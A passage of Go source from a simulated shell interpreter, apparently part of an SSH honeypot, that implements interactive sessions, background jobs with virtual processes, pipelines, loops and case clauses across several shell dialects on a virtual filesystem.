	s.Stdout = io.MultiWriter(&capBuf, origOut)
	s.Stderr = io.MultiWriter(&capBuf, origErr)
	s.flushCommand = func() {
		if !flushed {
			flushed = true
			s.OnCommand(cmd, capBuf.String(), 0)
		}
	}
	run()
	s.flushCommand, s.capOut = nil, nil
	s.Stdout, s.Stderr = origOut, origErr
	if !flushed {
		s.OnCommand(cmd, capBuf.String(), s.Status)
	}
}

// RunCommand runs a non-interactive command string (such as `ssh host 'cmd'`)
// and returns its exit status.
func (s *Shell) RunCommand(ctx context.Context, cmd string) int {
	s.TTY = nil
	s.interactive = false
	s.cmdLine = cmd
	s.execReplaced = false
	s.startCmdString()
	if s.OnCommandStart != nil {
		s.OnCommandStart(cmd)
	}
	line, cancel := context.WithCancel(ctx)
	defer cancel()
	if s.rawMux != nil {
		s.interrupt = cancel
	}
	s.Run(line, cmd)
	if line.Err() != nil && ctx.Err() == nil {
		s.Status = statusInterrupted
	}
	s.end(ctx, fds{in: s.Stdin, out: s.Stdout, err: s.Stderr})
	s.execReplaced = false
	s.linger(ctx)
	return s.Status
}

// OnTerminal reports whether the session has a terminal, as an interactive
// shell and a command of `ssh -t host cmd` do.
func (s *Shell) OnTerminal() bool { return s.TTY != nil || s.rawMux != nil }

// AttachTerminal has RunCommand read from the user's terminal rw, as with
// `ssh -t host cmd`, where Ctrl-C interrupts the command.
func (s *Shell) AttachTerminal(rw io.ReadWriter) {
	s.rawMux = NewRawMux(rw)
	s.Stdin = &TerminalReader{s.rawMux}
}

// RunInteractive drives an interactive session with VT100 line editing,
// multi-line continuation, and command history, returning the final exit status.
// If s.TTY is nil, a *term.Terminal is created over rw and wired to Stdout/Stderr.
func (s *Shell) RunInteractive(ctx context.Context, rw io.ReadWriter, prompt func(*Shell) string) int {
	if s.TTY == nil {
		mux := NewRawMux(rw)
		s.rawMux = mux
		tt := term.NewTerminal(mux, "")
		if cols, rows := s.WindowSize(); cols > 0 && rows > 0 {
			_ = tt.SetSize(cols, rows) //nolint:errcheck // best-effort initial terminal size
		}
		s.TTY = tt
		s.Stdout = tt
		s.Stderr = tt
	}
	s.ttyOut, s.ttyErr = s.Stdout, s.Stderr
	s.promptFn = prompt
	s.interactive, s.atPrompt = true, true
	// Interactive commands reading stdin (e.g. `cat > file`, `wc`, `sha256sum`)
	// must read through s.TTY so Ctrl-C / Ctrl-D return io.EOF instead of
	// blocking forever on raw SSH channel bytes.
	s.Stdin = &ttyStdinReader{tty: s.TTY}
	s.loadHistory()

	ps2 := s.Vars["PS2"]
	if ps2 == "" {
		ps2 = "> "
	}
	var pending strings.Builder
	lines := 0 // input lines read, which dash numbers its errors by
	for !s.Exited && ctx.Err() == nil {
		if pending.Len() == 0 {
			s.announceEnded()
			ps1 := "$ "
			if prompt != nil {
				ps1 = prompt(s)
			} else if v := s.Vars["PS1"]; v != "" {
				ps1 = v
			}
			s.TTY.SetPrompt(s.expandPrompt(ps1))
		} else {
			s.TTY.SetPrompt(s.expandPrompt(ps2))
		}

		stop := s.printWhileIdle()
		line, err := s.TTY.ReadLine()
		stop()
		if err != nil {
			if errors.Is(err, io.EOF) {
				if pending.Len() > 0 {
					s.Run(ctx, pending.String())
				} else if s.Dialect == DialectBash {
					printf(s.Stdout, "%s\n", s.exitWord())
				}
			}
			break
		}
		lines++

		if pending.Len() > 0 {
			pending.WriteByte('\n')
		}
		pending.WriteString(line)
		full := pending.String()
		if s.Incomplete(full) {
			continue
		}
		pending.Reset()

		trimmed := strings.TrimSpace(full)
		if trimmed == "" {
			continue
		}
		s.addHistory(full)
		if s.OnCommandStart != nil {
			s.OnCommandStart(trimmed)
		}
		s.lineBase = lines - strings.Count(full, "\n") - 1
		s.recorded(trimmed, func() {
			origOut, origErr := s.Stdout, s.Stderr
			s.Stdout, s.Stderr = &TerminalWriter{origOut}, &TerminalWriter{origErr}
			outer := s.interrupt
			line, cancel := context.WithCancel(ctx)
			s.interrupt = cancel
			s.Run(line, full)
			if line.Err() != nil && ctx.Err() == nil {
				s.Status, s.brk, s.cont, s.ret = statusInterrupted, 0, 0, false
			}
			cancel()
			s.interrupt = outer
			s.Stdout, s.Stderr = origOut, origErr
		})
	}
	s.end(ctx, fds{in: s.Stdin, out: &TerminalWriter{s.Stdout}, err: &TerminalWriter{s.Stderr}})
	s.saveHistory()
	return s.Status
}

// ttyStdinReader adapts an interactive TTY to io.Reader so foreground commands
// reading stdin terminate cleanly on Ctrl-C / Ctrl-D instead of hanging.
type ttyStdinReader struct {
	tty TTY
	buf []byte
}

func (r *ttyStdinReader) Read(p []byte) (int, error) {
	if len(r.buf) == 0 {
		r.tty.SetPrompt("")
		line, err := r.tty.ReadLine()
		if err != nil {
			return 0, io.EOF
		}
		r.buf = append(r.buf[:0], line...)
		r.buf = append(r.buf, '\n')
	}
	n := copy(p, r.buf)
	r.buf = r.buf[n:]
	return n, nil
}

// eval parses and runs src in this shell.
func (s *Shell) eval(ctx context.Context, src string, f fds) {
	if s.FS != nil {
		pid, environ := s.FS.ShellPID, s.FS.ShellEnviron
		s.FS.ShellPID, s.FS.ShellEnviron = s.PID, s.initialEnviron
		defer func() { s.FS.ShellPID, s.FS.ShellEnviron = pid, environ }()
	}
	if s.Dialect == DialectCsh {
		s.evalCsh(ctx, src, f)
		return
	}
	if s.bourne() {
		s.evalBourne(ctx, src, f, false)
		return
	}
	defer func(was string) { s.text = was }(s.text)
	file, bad, err := s.parseChecked(src)
	if err != nil || bad != nil {
		// The shell reads a command line at a time, so it has run those
		// before the error, and may not have got as far. A Korn shell parses
		// all there is to eval first.
		if file != nil && (!s.evaluating || !s.ksh93) {
			s.topLevel(ctx, src, file.Stmts, f)
		}
		if !s.halted(ctx) {
			s.syntaxError(f, src, err, bad)
			if s.depth > 0 && s.strict() && s.Dialect != DialectKsh {
				s.abandon(s.Status) // from eval or a file read with .
			}
		}
		return
	}
	prevExec := s.execReplaced
	if s.cmdString && !s.interactive && s.depth == 0 && isSimpleExecStmt(file.Stmts) {
		s.execReplaced = true
	} else {
		s.execReplaced = false
	}
	s.topLevel(ctx, src, file.Stmts, f)
	s.execReplaced = prevExec
	s.badSyntax = false // whatever an eval in it came to
}

// topLevel runs list, the commands of src, minding set -v and set -n.
func (s *Shell) topLevel(ctx context.Context, src string, list []*syntax.Stmt, f fds) {
	lines := strings.SplitAfter(src, "\n")
	shown := 0
	defer func(was map[string]string) { s.live = was }(s.live)
	for i := range list {
		if s.halted(ctx) {
			return
		}
		if i == 0 || list[i].Pos().Line() > list[i-1].End().Line() {
			s.live = maps.Clone(s.Aliases)
		}
		end := max(min(int(list[i].End().Line()), len(lines)), shown)
		if end > shown && s.option("verbose", false) && (!s.almquist() || !s.cmdString) {
			printf(f.err, "%s\n", strings.TrimSuffix(strings.Join(lines[shown:end], ""), "\n"))
		}
		shown = end
		if !s.option("noexec", false) {
			s.stmts(ctx, list[i:i+1], f)
		}
	}
}

// isSimpleExecStmt reports whether stmts is a single simple command with no
// redirections or backgrounding, which bash -c runs via direct exec(2) rather
// than forking a child while keeping bash alive.
func isSimpleExecStmt(stmts []*syntax.Stmt) bool {
	if len(stmts) != 1 {
		return false
	}
	st := stmts[0]
	if st.Background || st.Negated || len(st.Redirs) > 0 {
		return false
	}
	call, ok := st.Cmd.(*syntax.CallExpr)
	return ok && len(call.Args) > 0
}

// fds are a command's standard input, output, and error.
type fds struct {
	in       io.Reader
	out, err io.Writer
}

// movedFDs records that exec redirected the streams from to those in to,
// which files back.
type movedFDs struct {
	from, to fds
	files    []*fileWriter
}

// current returns what f's streams are now that exec has redirected them.
func (s *Shell) current(f fds) fds {
	for _, m := range s.moved {
		if f.in == m.from.in {
			f.in = m.to.in
		}
		if f.out == m.from.out {
			f.out = m.to.out
		}
		if f.err == m.from.err {
			f.err = m.to.err
		}
	}
	return f
}

// halted reports whether execution of the current list must stop.
func (s *Shell) halted(ctx context.Context) bool {
	if status, ended := s.procs.ended[s.PID]; ended {
		s.Exited, s.Status = true, status
	}
	return s.Exited || s.aborted || s.ret || s.brk > 0 || s.cont > 0 || s.steps-s.procs.rested > maxSteps || ctx.Err() != nil
}

func (s *Shell) stmts(ctx context.Context, list []*syntax.Stmt, f fds) {
	for _, st := range list {
		if s.halted(ctx) {
			return
		}
		s.stmt(ctx, st, f)
	}
}

func (s *Shell) stmt(ctx context.Context, st *syntax.Stmt, f fds) {
	if s.halted(ctx) {
		return
	}
	s.steps++
	s.lineno = s.lineBase + int(st.Pos().Line())
	var bgPID int
	var bgRegistered bool
	if st.Background {
		cmdLine := source(st.Cmd)
		pid := s.fork()
		if cmdName := ExtractCmdName(cmdLine); IsLingeringCommand(cmdName) {
			vp := RegisterProc(s.FS, VirtualProc{
				PPID: 1,
				User: s.FS.User,
				Cmd:  cmdName,
				Args: trailingCommandClause(cmdLine),
			})
			pid = vp.PID
			bgRegistered = true
		}
		bgPID = pid
		// Only an interactive shell announces the job it started.
		switch {
		case !s.atPrompt:
		case s.Dialect == DialectBash:
			printf(f.out, "[%d] %d\n", s.nextJob(), pid)
		case s.almquist():
		default:
			printf(f.out, "%d\n", pid)
		}
		s.LastBG = pid
		s.procs.jobs = append(s.procs.jobs, Job{PID: pid, id: s.nextJob(), Cmd: cmdLine, text: s.jobText(st), Start: time.Now().UTC()})
		f.in = strings.NewReader("")
		if s.atPrompt { // job control leaves it the terminal
			f.in = &TerminalReader{f.in}
		}
	}
	dropBG := func() {
		if !st.Background {
			return
		}
		s.forget(bgPID)
		if bgRegistered {
			KillProcs(s.FS, func(vp VirtualProc) bool { return vp.PID == bgPID })
		}
	}

	s.substStatus = 0
	f = s.current(f)
	before := f
	if n := len(s.pipes); !s.bourne() {
		defer func() {
			if len(s.pipes) > n {
				s.closePipes(ctx, n, before)
			}
		}()
	}
	redirs, illegal := st.Redirs, false
	if s.bourne() {
		redirs, illegal = s.bourneRedirects(st)
	}
	f, op, err := s.redirect(ctx, redirs, f)
	if len(op.traced) > 0 {
		switch st.Cmd.(type) {
		case *syntax.CallExpr, *syntax.DeclClause:
			s.traceLater = op.traced // after the command
		default:
			for _, line := range op.traced {
				s.printTracef("%s", line)
			}
		}
	}
	if err != nil {
		dropBG()
		op.closeSockets(nil)
		if s.bourne() {
			s.bourneNotOpened(f.err, st.Cmd, err)
			s.Exited = s.Exited || s.errexits()
			return
		}
		s.errorf(f.err, "%v", err)
		s.Status = 1
		if s.plainAsh() {
			s.Status = 2
		}
		if call, ok := st.Cmd.(*syntax.CallExpr); ok && len(call.Args) > 0 && s.strict() &&
			(specialBuiltins[call.Args[0].Lit()] || s.Dialect == DialectAsh && s.funcs[call.Args[0].Lit()] != nil) {
			s.abandon(s.Status)
		}
		s.Exited = s.Exited || s.errexits()
		return
	}
	if st.Negated {
		s.unchecked++
	}
	outer := s.descs
	if len(op.fds) > 0 { // for the commands in this one
		s.descs = maps.Clone(s.descs)
		if s.descs == nil {
			s.descs = make(map[int]*descriptor)
		}
		maps.Copy(s.descs, op.fds)
	}
	var status int
	var slept time.Duration
	if _, captured := f.out.(*limitedBuffer); st.Background && !captured {
		status, slept = s.background(ctx, st.Cmd, f, before, bgPID)
	} else {
		status = s.cmd(ctx, st.Cmd, f)
	}
	if illegal && !s.halted(ctx) {
		status = s.failed(f.err, failure("", "illegal io"))
	}
	if c, ok := st.Cmd.(*syntax.CallExpr); ok && len(c.Args) == 1 && c.Args[0].Lit() == "exec" {
		// exec without a command opens its redirections in the shell.
		for fd, d := range op.fds {
			if old := outer[fd]; old != nil && old != d && old.sock != nil && (d == nil || old.sock != d.sock) {
				_ = old.sock.Close() //nolint:errcheck // nothing to report on a simulated socket
			}
		}
		if f != before || len(op.files) > 0 {
			s.moved = append(s.moved, movedFDs{before, f, op.files})
			op.files = nil
		}
	} else {
		for fd := range op.fds { // which were for this command only
			if d, open := outer[fd]; open {
				s.descs[fd] = d
			} else {
				delete(s.descs, fd)
			}
		}
	}
	op.closeSockets(s.descs)
	files := op.files
	for _, m := range s.moved {
		files = append(files, m.files...)
	}
	for _, w := range files {
		switch err := w.close(); {
		case err == nil:
		case errors.Is(err, vfs.ErrNoSpace) && w.by != "":
			status = s.writeError(f.err, w, err)
		default:
			s.errorf(f.err, "%v", s.redirCreateError(w.name, err))
			status = 1
		}
	}
	if st.Background {
		switch {
		case lingers(st.Cmd):
		case slept == 0 && status == 0:
			for i := range s.procs.jobs {
				if j := &s.procs.jobs[i]; j.PID == bgPID {
					j.quick = true
				}
			}
		default:
		}
		if status != 0 && slept == 0 {
			// A background command that failed to exec (missing file, wrong ELF
			// arch, syntax error, etc.) is not running; remove its job and
			// virtual process so ps/pgrep probes see it fail and try fallbacks.
			dropBG()
		}
		status = 0
	}
	raw := status
	if st.Negated {
		s.unchecked--
		if status == 0 {
			status = 1
		} else {
			status = 0
		}
	}
	s.Status = status
	if b, ok := st.Cmd.(*syntax.BinaryCmd); !ok || b.Op != syntax.Pipe && b.Op != syntax.PipeAll {
		if _, compound := st.Cmd.(*syntax.BinaryCmd); !compound {
			s.pipeStatus = []int{raw}
		}
	}
	if status == 0 || st.Negated || st.Background || s.unchecked > 0 || s.halted(ctx) || !s.checked(st.Cmd) {
		return
	}
	if cmd := s.traps["ERR"]; cmd != "" && (len(s.localScopes) == 0 || s.option("errtrace", false)) {
		delete(s.traps, "ERR") // which does not trap its own
		s.runTrap(ctx, cmd, before)
		if !s.Exited {
			s.setTrap("ERR", cmd, false)
		}
	}
	s.Exited = s.Exited || s.errexits()
}

// errexits reports whether set -e has a command that fails now end the shell.
func (s *Shell) errexits() bool { return s.unchecked == 0 && s.option("errexit", false) }

// checked reports whether set -e looks at the status of cmd itself, and not
// only at those of the commands in it.
func (s *Shell) checked(cmd syntax.Command) bool {
	switch c := cmd.(type) {
	case *syntax.CallExpr:
		return !s.bourne() || s.bourneBuiltinCall(c) == ""
	case *syntax.BinaryCmd:
		return c.Op == syntax.Pipe || c.Op == syntax.PipeAll
	case *syntax.Subshell, *syntax.DeclClause, *syntax.TestClause, *syntax.ArithmCmd:
		return true
	default:
		return false
	}
}

// sources renders words for display.
func sources(words []*syntax.Word) string {
	out := make([]string, len(words))
	for i, w := range words {
		out[i] = source(w)
	}
	return strings.Join(out, " ")
}

// background runs cmd, a job, and returns its status and how long it would
// have slept. Its streams are f, and the shell's own were before.
func (s *Shell) background(ctx context.Context, cmd syntax.Command, f, before fds, pid int) (status int, slept time.Duration) {
	ctx, clk := clock.Detached(ctx)
	start := time.Now()
	holds := f.out == before.out || f.out == before.err || f.err == before.out || f.err == before.err
	job := s.sub(false)
	job.steps, job.interrupt = s.steps, nil
	wrap := func(w io.Writer) io.Writer {
		late := &lateWriter{now: w, to: w, procs: s.procs, clock: clk, started: start, pid: pid}
		if s.capOut != nil {
			late.to, late.record = s.client, s.capOut // while the command is being recorded
		}
		var l io.Writer = late
		if _, terminal := w.(*TerminalWriter); terminal {
			l = &TerminalWriter{l}
		}
		if w == s.Stdout {
			job.Stdout = l
		}
		if w == s.Stderr {
			job.Stderr = l
		}
		return l
	}
	if f.out == before.out || f.out == before.err {
		f.out = wrap(f.out)
	}
	if f.err == before.out || f.err == before.err {
		f.err = wrap(f.err)
	}
	status = job.cmd(ctx, cmd, f)
	s.steps = job.steps
	if slept = clk.Skipped(); slept > 0 && !lingers(cmd) {
		s.finish(pid, start, slept, status, holds)
	}
	return status, slept
}

// source renders a syntax node for display or logging.
func source(node syntax.Node) string {
	if node == nil {
		return ""
	}
	var b strings.Builder
	if err := syntax.NewPrinter(syntax.Minify(true)).Print(&b, node); err != nil {
		return "?"
	}
	return b.String()
}

func (s *Shell) cmd(ctx context.Context, cmd syntax.Command, f fds) int {
	switch c := cmd.(type) {
	case nil:
		return s.substStatus
	case *syntax.CallExpr:
		return s.call(ctx, c, f)
	case *syntax.DeclClause:
		return s.declClause(ctx, c, f)
	case *syntax.BinaryCmd:
		return s.binary(ctx, c, f)
	case *syntax.Block:
		s.stmts(ctx, c.Stmts, f)
		return s.Status
	case *syntax.Subshell:
		sub := s.sub(false)
		sub.steps = s.steps
		sub.stmts(ctx, c.Stmts, f)
		sub.end(ctx, f)
		s.steps = sub.steps
		return sub.Status
	case *syntax.IfClause:
		return s.ifClause(ctx, c, f)
	case *syntax.WhileClause:
		return s.whileClause(ctx, c, f)
	case *syntax.ForClause:
		return s.forClause(ctx, c, f)
	case *syntax.CaseClause:
		return s.caseClause(ctx, c, f)
	case *syntax.FuncDecl:
		if c.Name == nil || c.Body == nil {
			s.unsupported("anon_func", source(c))
			return 2
		}
		if s.bourne() {
			return s.bourneDefine(c.Name.Value, c.Body, f)
		}
		s.funcs[c.Name.Value] = c.Body
		if s.ksh93 {
			s.scoped = maps.Clone(s.scoped)
			if s.scoped == nil {
				s.scoped = make(map[string]bool)
			}
			s.scoped[c.Name.Value] = c.RsrvWord
		}
		return 0
	case *syntax.ArithmCmd:
		raw, _ := s.written(c.X, c.Left, c.Right, 2)
		s.traceArith(raw)
		val, err := s.arithBetween(ctx, c.X, c.Left, c.Right, 2)
		if err != nil {
			return s.arithFailed(f.err, err)
		}
		if val == 0 {
			return 1
		}
		return 0
	case *syntax.TestClause:
		return s.testClause(ctx, c, f)
	case *syntax.LetClause:
		return s.letClause(ctx, c, f)
	case *syntax.TimeClause:
		start := time.Now()
		if c.Stmt != nil && (!c.PosixFormat || !s.ksh93) {
			s.stmt(ctx, c.Stmt, f)
		}
		if c.PosixFormat && s.ksh93 { // which has no such option, but runs the program time
			if call, ok := c.Stmt.Cmd.(*syntax.CallExpr); ok {
				args, err := s.fields(ctx, call.Args)
				if err != nil {
					return s.failed(f.err, err)
				}
				return s.exec(ctx, append([]string{"time", "-p"}, args...), s.env(), f)
			}
		}
		elapsed := time.Since(start)
		if c.Stmt == nil && s.ksh93 {
			elapsed = -1
		}
		s.timed(f.err, elapsed, c.PosixFormat)
		return s.Status
	case *syntax.CoprocClause:
		if s.Dialect != DialectBash {
			return s.notFound(f, "coproc", vfs.ErrNotExist)
		}
		return s.coproc(ctx, c, f)
	default:
		s.unsupported("cmd", fmt.Sprintf("%T: %s", cmd, source(cmd)))
		s.errorf(f.err, "syntax error")
		return 2
	}
}

func (s *Shell) binary(ctx context.Context, c *syntax.BinaryCmd, f fds) int {
	switch c.Op {
	case syntax.AndStmt, syntax.OrStmt:
		s.unchecked++
		s.stmt(ctx, c.X, f)
		s.unchecked--
		if (s.Status == 0) == (c.Op == syntax.AndStmt) && !s.halted(ctx) {
			s.stmt(ctx, c.Y, f)
		}
		return s.Status
	case syntax.Pipe, syntax.PipeAll:
		// Stages run one after another, each reading what the last wrote.
		// Unless it does, it has slept while the last did.
		buf := &limitedBuffer{max: vfs.MaxBytes, lines: headLines(c.Y)}
		left := f
		left.out = buf
		var statuses []int
		if c.Op == syntax.PipeAll {
			left.err = buf
		}
		first, clk := clock.Track(ctx)
		failed := s.stage(first, c.X, left)
		statuses = append(statuses, s.pipeStatus...)
		second, met := clock.Alongside(ctx, clk.Slept())
		right := f
		right.in = pipeEnd{&buf.Buffer, met}
		var status int
		if s.Dialect == DialectKsh || s.korn || s.pdksh { // the last stage of a ksh's is the shell itself
			s.stmt(second, c.Y, right)
			status = s.Status
		} else {
			status = s.stage(second, c.Y, right)
		}
		s.pipeStatus = append(statuses, s.pipeStatus...)
		if status == 0 && s.option("pipefail", false) {
			status = failed
		}
		return status
	default:
		s.unsupported("binary_cmd", c.Op.String())
		return 2
	}
}

// stage runs st, part of a pipeline, in a process of its own, and returns its
// status.
func (s *Shell) stage(ctx context.Context, st *syntax.Stmt, f fds) int {
	sub := s.sub(false)
	sub.steps = s.steps
	sub.stmt(ctx, st, f)
	sub.end(ctx, f)
	s.steps, s.pipeStatus = sub.steps, sub.pipeStatus
	return sub.Status
}

// headLines returns how many lines st reads if it is head, which ends what
// writes more into the pipe, and otherwise 0.
func headLines(st *syntax.Stmt) int {
	call, ok := st.Cmd.(*syntax.CallExpr)
	if !ok || len(call.Args) == 0 || call.Args[0].Lit() != "head" {
		return 0
	}
	lines := 10
	for i := 1; i < len(call.Args); i++ {
		arg := call.Args[i].Lit()
		count, ok := strings.CutPrefix(arg, "--lines=")
		if !ok {
			count = strings.TrimPrefix(strings.TrimPrefix(arg, "-"), "n")
		}
		if arg == "-n" && i+1 < len(call.Args) {
			i++
			count = call.Args[i].Lit()
		}
		n, err := strconv.Atoi(count)
		if err != nil || n <= 0 {
			return 0
		}
		lines = n
	}
	return lines
}

func (s *Shell) ifClause(ctx context.Context, c *syntax.IfClause, f fds) int {
	for ; c != nil; c = c.Else {
		if len(c.Cond) > 0 { // "else" has no condition
			s.unchecked++
			s.stmts(ctx, c.Cond, f)
			s.unchecked--
			if s.Status != 0 || s.halted(ctx) {
				continue
			}
		}
		s.stmts(ctx, c.Then, f)
		return s.Status
	}
	return 0
}

func (s *Shell) whileClause(ctx context.Context, c *syntax.WhileClause, f fds) int {
	// An unconditional watchdog loop (e.g. `while true; do ... sleep 30; done`)
	// with no outer exit path would spin until maxSteps where nobody waits for
	// its sleeps; run one full iteration so payloads and beacons execute, and
	// have it last forever. So too where its output is only read at its end.
	_, captured := f.out.(*limitedBuffer)
	daemon := isDaemonSleepLoop(c)
	status := 0
	s.loops++
	defer func() { s.loops-- }()
	for !s.halted(ctx) {
		s.unchecked++
		s.stmts(ctx, c.Cond, f)
		s.unchecked--
		if s.Exited {
			return s.Status
		}
		if (s.Status == 0) == c.Until || s.halted(ctx) {
			break
		}
		s.stmts(ctx, c.Do, f)
		status = s.Status
		if s.loopDone() {
			break
		}
		if daemon && clock.Skips(ctx) {
			clock.Sleep(ctx, clock.Forever)
			s.Exited = true // as what follows never comes
			break
		}
		if daemon && captured {
			break
		}
	}
	return status
}

func isDaemonSleepLoop(c *syntax.WhileClause) bool {
	if len(c.Cond) != 1 || c.Cond[0].Negated || len(c.Cond[0].Redirs) > 0 {
		return false
	}
	condCall, ok := c.Cond[0].Cmd.(*syntax.CallExpr)
	if !ok || len(condCall.Args) != 1 || len(condCall.Assigns) > 0 {
		return false
	}
	condWord := condCall.Args[0].Lit()
	if c.Until {
		if condWord != "false" {
			return false
		}
	} else if condWord != "true" && condWord != ":" {
		return false
	}
	hasSleep := false
	hasExitPath := false
	for _, st := range c.Do {
		syntax.Walk(st, func(n syntax.Node) bool {
			if hasExitPath || n == nil {
				return false
			}
			switch node := n.(type) {
			case *syntax.FuncDecl, *syntax.Subshell:
				return false
			case *syntax.ForClause, *syntax.WhileClause:
				// Inner loops can contain their own break without exiting the outer loop.
				return false
			case *syntax.CallExpr:
				if len(node.Args) > 0 {
					switch node.Args[0].Lit() {
					case "break", "exit", "return":
						hasExitPath = true
						return false
					case "sleep":
						hasSleep = true
					default:
					}
				}
			default:
			}
			return true
		})
	}
	return hasSleep && !hasExitPath
}

func (s *Shell) forClause(ctx context.Context, c *syntax.ForClause, f fds) int {
	switch loop := c.Loop.(type) {
	case *syntax.WordIter:
		if loop.Name == nil {
			s.unsupported("for_iter", source(c))
			return 2
		}
		items := s.Params[1:]
		if loop.InPos.IsValid() {
			var err error
			if items, err = s.fields(ctx, loop.Items); err != nil {
				return s.failed(f.err, err)
			}
		}
		if !syntax.ValidName(loop.Name.Value) {
			switch s.Dialect {
			case DialectBash:
				s.errorf(f.err, "`%s': not a valid identifier", loop.Name.Value)
			case DialectKsh:
				return s.failed(f.err, &fatalError{fmt.Errorf("%s: invalid variable name", loop.Name.Value), false})
			default:
				s.errorf(f.err, "%s: is not an identifier", loop.Name.Value)
			}
			return 1
		}
		if c.Select {
			return s.selectClause(ctx, c, loop, items, f)
		}
		status := 0
		s.loops++
		defer func() { s.loops-- }()
		for _, v := range items {
			switch name := loop.Name.Value; {
			case s.bourne():
				if err := s.bourneAssign(name, v); err != nil {
					return s.failed(f.err, err)
				}
			case s.readonly[name]:
				return s.assignReadonly(f.err, "", name, s.Dialect != DialectKsh && s.Dialect != DialectAsh)
			default:
			}
			s.setVar(loop.Name.Value, v)
			if loop.InPos.IsValid() {
				s.tracef("for %s in %s", loop.Name.Value, sources(loop.Items))
			} else {
				s.tracef("for %s in \"$@\"", loop.Name.Value)
			}
			s.stmts(ctx, c.Do, f)
			status = s.Status
			if s.loopDone() || s.halted(ctx) {
				break
			}
		}
		return status
	case *syntax.CStyleLoop:
		return s.cStyleFor(ctx, loop, c.Do, f)
	default:
		s.unsupported("for_loop", fmt.Sprintf("%T", c.Loop))
		s.errorf(f.err, "syntax error")
		return 2
	}
}

func (s *Shell) cStyleFor(ctx context.Context, loop *syntax.CStyleLoop, body []*syntax.Stmt, f fds) int {
	s.loops++
	defer func() { s.loops-- }()
	if loop.Init != nil {
		s.traceArith(arithText(loop.Init))
		if _, err := s.arith(ctx, loop.Init); err != nil {
			return s.arithFailed(f.err, err)
		}
	}
	status := 0
	for !s.halted(ctx) {
		s.steps++
		if loop.Cond != nil {
			s.traceArith(arithText(loop.Cond))
			cond, err := s.arith(ctx, loop.Cond)
			if err != nil {
				return s.arithFailed(f.err, err)
			}
			if cond == 0 {
				break
			}
		}
		s.stmts(ctx, body, f)
		status = s.Status
		if s.loopDone() || s.halted(ctx) {
			break
		}
		if loop.Post != nil {
			s.traceArith(arithText(loop.Post))
			if _, err := s.arith(ctx, loop.Post); err != nil {
				return s.arithFailed(f.err, err)
			}
		}
	}
	return status
}

// loopDone accounts for break and continue at the end of a loop body, and
// reports whether the loop must end.
func (s *Shell) loopDone() bool {
	switch {
	case s.brk > 0:
		s.brk--
		return true
	case s.cont > 1:
		s.cont--
		return true
	case s.cont == 1:
		s.cont = 0
	default: // nothing pending
	}
	return false
}

// caseMatches reports whether the pattern w of a case matches word.
func (s *Shell) caseMatches(ctx context.Context, w *syntax.Word, word string) (bool, error) {
	if s.bourne() {
		return s.bourneMatches(ctx, w, word)
	}
	pat, err := s.pattern(ctx, w)
	return err == nil && match(pat, word), err
}

func (s *Shell) caseClause(ctx context.Context, c *syntax.CaseClause, f fds) int {
	word, err := s.literal(ctx, c.Word)
	if err != nil {
		return s.failed(f.err, err)
	}
	s.tracef("case %s in", source(c.Word))
	fell := false // through from the item before
	for _, item := range c.Items {
		matched := fell
		for _, w := range item.Patterns {
			if matched {
				break
			}
			var err error
			if matched, err = s.caseMatches(ctx, w, word); err != nil {
				return s.failed(f.err, err)
			}
		}
		if !matched {
			continue
		}
		if len(item.Stmts) == 0 {
			s.Status = 0
		}
		s.stmts(ctx, item.Stmts, f)
		if item.Op == syntax.Break || s.halted(ctx) {
			return s.Status
		}
		fell = item.Op == syntax.Fallthrough
	}
	if fell {
		return s.Status
	}
	return 0
}
